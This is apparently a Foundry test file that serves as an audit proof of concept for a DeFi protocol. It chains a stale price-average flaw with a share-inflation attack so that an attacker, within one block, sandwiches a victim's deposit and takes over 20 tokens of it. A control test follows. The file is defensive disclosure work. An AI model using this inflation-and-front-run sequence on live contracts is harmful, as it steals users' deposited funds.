// SPDX-License-Identifier: GPL-3.0-or-later
pragma solidity ^0.8.30;

import "forge-std/Test.sol";
import {Covenant, MarketId, MarketParams} from "../../src/Covenant.sol";
import {LatentSwapLEX} from "../../src/lex/latentswap/LatentSwapLEX.sol";
import {FixedPoint} from "../../src/lex/latentswap/libraries/FixedPoint.sol";
import {AssetType, SwapParams, RedeemParams, MintParams, IERC20, TokenPrices} from "../../src/interfaces/ICovenant.sol";
import {ILatentSwapLEX, LexConfig} from "../../src/lex/latentswap/interfaces/ILatentSwapLEX.sol";
import {MockOracle} from "../mocks/MockOracle.sol";
import {MockERC20} from "../mocks/MockERC20.sol";
import {LSErrors} from "../../src/lex/latentswap/libraries/LSErrors.sol";
import {LatentSwapLib} from "../../src/periphery/libraries/LatentSwapLib.sol";

contract CHNH1Test is Test {
    uint160 internal constant P_MAX = uint160((1095445 * FixedPoint.Q96) / 1000000);
    uint160 internal constant P_MIN = uint160(FixedPoint.Q192 / P_MAX);
    uint32 internal constant DURATION = 30 * 24 * 60 * 60;
    uint8 internal constant SWAP_FEE = 0;
    int64 internal constant LN_RATE_BIAS = 5012540000000000;

    Covenant covenant;
    LatentSwapLEX lex;
    MockOracle oracle;
    MockERC20 base;
    MockERC20 quote;
    MarketId mid;
    MarketParams mp;
    IERC20 aT;
    IERC20 zT;
    address attacker = address(0xA77);
    address victim = address(0xB0B);
    address whale = address(0x3A1E);

    function setUp() public {
        oracle = new MockOracle(address(this));
        base = new MockERC20(address(this), "Base", "BASE", 18);
        quote = new MockERC20(address(this), "Quote", "QTE", 18);
        covenant = new Covenant(address(this));
        uint160 limH = LatentSwapLib.getSqrtPriceFromLTVX96(P_MIN, P_MAX, 9500);
        uint160 limMax = LatentSwapLib.getSqrtPriceFromLTVX96(P_MIN, P_MAX, 9999);
        lex = new LatentSwapLEX(address(this), address(covenant), P_MAX, P_MIN, limH, limMax, LN_RATE_BIAS, DURATION, SWAP_FEE);
        covenant.setEnabledLEX(address(lex), true);
        covenant.setEnabledCurator(address(oracle), true);
        mp = MarketParams({baseToken: address(base), quoteToken: address(quote), curator: address(oracle), lex: address(lex)});
        mid = covenant.createMarket(mp, hex"");
        LexConfig memory cfg = ILatentSwapLEX(address(lex)).getLexConfig(mid);
        aT = IERC20(cfg.aToken);
        zT = IERC20(cfg.zToken);
        base.mint(attacker, 1_000_000e18);
        base.mint(victim, 1_000_000e18);
        vm.prank(attacker); base.approve(address(covenant), type(uint256).max);
        vm.prank(victim); base.approve(address(covenant), type(uint256).max);
        base.mint(whale, 1_000_000e18);
        vm.prank(whale); base.approve(address(covenant), type(uint256).max);
    }

    function _mint(address who, uint256 amt) internal returns (uint256 a, uint256 z) {
        vm.prank(who);
        (a, z) = covenant.mint(MintParams({marketId: mid, marketParams: mp, baseAmountIn: amt, to: who,
            minATokenAmountOut: 0, minZTokenAmountOut: 0, data: hex"", msgValue: 0}));
    }

    function _swap(address who, AssetType i, AssetType o, uint256 amt) internal returns (uint256) {
        vm.prank(who);
        return covenant.swap(SwapParams({marketId: mid, marketParams: mp, assetIn: i, assetOut: o, to: who,
            amountSpecified: amt, amountLimit: 0, isExactIn: true, data: hex"", msgValue: 0}));
    }

    function _previewSwap(AssetType i, AssetType o, uint256 amt) internal view returns (bool ok, uint256 out) {
        try covenant.previewSwap(SwapParams({marketId: mid, marketParams: mp, assetIn: i, assetOut: o, to: attacker,
            amountSpecified: amt, amountLimit: 0, isExactIn: true, data: hex"", msgValue: 0})) returns (uint256 r, uint128, uint128, TokenPrices memory) {
            return (true, r);
        } catch { return (false, 0); }
    }

    function _redeem(address who, uint256 a, uint256 z) internal returns (uint256) {
        vm.prank(who);
        return covenant.redeem(RedeemParams({marketId: mid, marketParams: mp, aTokenAmountIn: a, zTokenAmountIn: z,
            to: who, minAmountOut: 0, data: hex"", msgValue: 0}));
    }

    function _log(string memory tag) internal {
        console2.log(tag);
        emit log_named_uint("  baseSupply", uint256(covenant.getMarketState(mid).baseSupply));
        emit log_named_uint("  aSupply", aT.totalSupply());
        emit log_named_uint("  zSupply", zT.totalSupply());
    }

    function _maxZeroOut(uint256 hi) internal view returns (uint256 lo) {
        lo = 0;
        while (lo < hi) {
            uint256 m = (lo + hi + 1) / 2;
            (bool ok, uint256 out) = _previewSwap(AssetType.DEBT, AssetType.LEVERAGE, m);
            if (ok && out == 0) lo = m; else hi = m - 1;
        }
    }

    function _inflate(uint256 targetBase) internal { _inflate(targetBase, 2 hours); }

    function _inflate(uint256 targetBase, uint256 dt) internal {
        // step 1: tiny first mint -> aSupply tiny
        _mint(attacker, 3);
        _log("after tiny mint");
        uint256 rounds;
        while (covenant.getMarketState(mid).baseSupply < targetBase && rounds < 200) {
            rounds++;
            uint256 bs = covenant.getMarketState(mid).baseSupply;
            // add base, receive only zTokens (aSupply unchanged)
            _swap(attacker, AssetType.BASE, AssetType.DEBT, bs < (1 << 60) ? bs : bs / 2);
            // burn zTokens into aToken equity for zero aToken output
            for (uint256 k; k < 8; k++) {
                uint256 zb = zT.balanceOf(attacker);
                uint256 amt = _maxZeroOut(zb);
                if (amt == 0) break;
                _swap(attacker, AssetType.DEBT, AssetType.LEVERAGE, amt);
            }
            if (dt > 0) vm.warp(block.timestamp + dt);
        }
        emit log_named_uint("rounds", rounds);
        // bring the dex price back towards target so later mints get normal zTokens
        _swap(attacker, AssetType.BASE, AssetType.DEBT, covenant.getMarketState(mid).baseSupply / 2);
        if (dt > 0) vm.warp(block.timestamp + dt);
    }


    function _etwap() internal view returns (uint256) { return ILatentSwapLEX(address(lex)).getLexState(mid).lastETWAPBaseSupply; }

    // An honest LP builds a 100-token market for 6h, then exits fully (DOS-H1 precondition: ETWAP stays ~100).
    function _honestMarketThenEmptied() internal {
        _mint(whale, 100e18);
        for (uint256 i; i < 72; i++) { vm.warp(block.timestamp + 5 minutes); covenant.updateState(mid, mp, hex"", 0); }
        _redeem(whale, aT.balanceOf(whale), zT.balanceOf(whale));
        assertEq(covenant.getMarketState(mid).baseSupply, 0);
        assertEq(aT.totalSupply(), 0);
        vm.warp(block.timestamp + 12);
    }

    // CHAIN: stale ETWAP (DOS-H1) lets the VLT-H1 inflation run to tens of tokens in ONE block,
    // so it can sandwich a specific large pending deposit into a re-opened market.
    function test_CHN_H1_staleEtwapMakesLargeInflationAtomic() public {
        _honestMarketThenEmptied();
        emit log_named_uint("stale ETWAP after empty", _etwap());
        uint256 t0 = block.timestamp;
        uint256 atkBefore = base.balanceOf(attacker);
        _inflate(60e18, 0); // front-run: no time passes
        (uint256 va, uint256 vz) = _mint(victim, 40e18); // victim's pending tx, minATokenAmountOut = 0
        assertEq(block.timestamp, t0, "not same block");
        _log("after victim mint");
        emit log_named_uint("victim aTokens", va);
        assertEq(va, 0, "victim got aTokens");
        assertEq(aT.balanceOf(attacker), aT.totalSupply());
        // later: victim exits with its zTokens, attacker exits fully
        uint256 vBefore = base.balanceOf(victim) + 40e18;
        vm.warp(block.timestamp + 1 hours);
        _redeem(victim, 0, vz);
        emit log_named_uint("victim loss", vBefore - base.balanceOf(victim));
        vm.warp(block.timestamp + 1 hours);
        _redeem(attacker, aT.balanceOf(attacker), zT.balanceOf(attacker));
        emit log_named_uint("attacker profit", base.balanceOf(attacker) - atkBefore);
        assertGt(base.balanceOf(attacker), atkBefore + 20e18, "attacker profit < 20 tokens");
        assertGt(vBefore - base.balanceOf(victim), 20e18, "victim loss < 20 tokens");
    }

    // Control: on a fresh market (ETWAP = 0) the same same-block inflation stops with MintCapExceeded just above 2^noCap.
    function test_CHN_H1_control_freshMarketCapsSameBlockInflation() public {
        _mint(attacker, 3);
        bytes4 reason;
        for (uint256 r; r < 200; r++) {
            uint256 bs = covenant.getMarketState(mid).baseSupply;
            if (bs >= 60e18) break;
            vm.prank(attacker);
            try covenant.swap(SwapParams({marketId: mid, marketParams: mp, assetIn: AssetType.BASE, assetOut: AssetType.DEBT, to: attacker,
                amountSpecified: bs < (1 << 60) ? bs : bs / 2, amountLimit: 0, isExactIn: true, data: hex"", msgValue: 0})) {}
            catch (bytes memory err) { reason = bytes4(err); break; }
            for (uint256 k; k < 8; k++) {
                uint256 amt = _maxZeroOut(zT.balanceOf(attacker));
                if (amt == 0) break;
                _swap(attacker, AssetType.DEBT, AssetType.LEVERAGE, amt);
            }
        }
        emit log_named_uint("max same-block baseSupply on fresh market", covenant.getMarketState(mid).baseSupply);
        emit log_named_bytes32("revert selector", bytes32(reason));
        assertEq(reason, LSErrors.E_LEX_MintCapExceeded.selector);
        assertLt(covenant.getMarketState(mid).baseSupply, 3e18);
    }
}
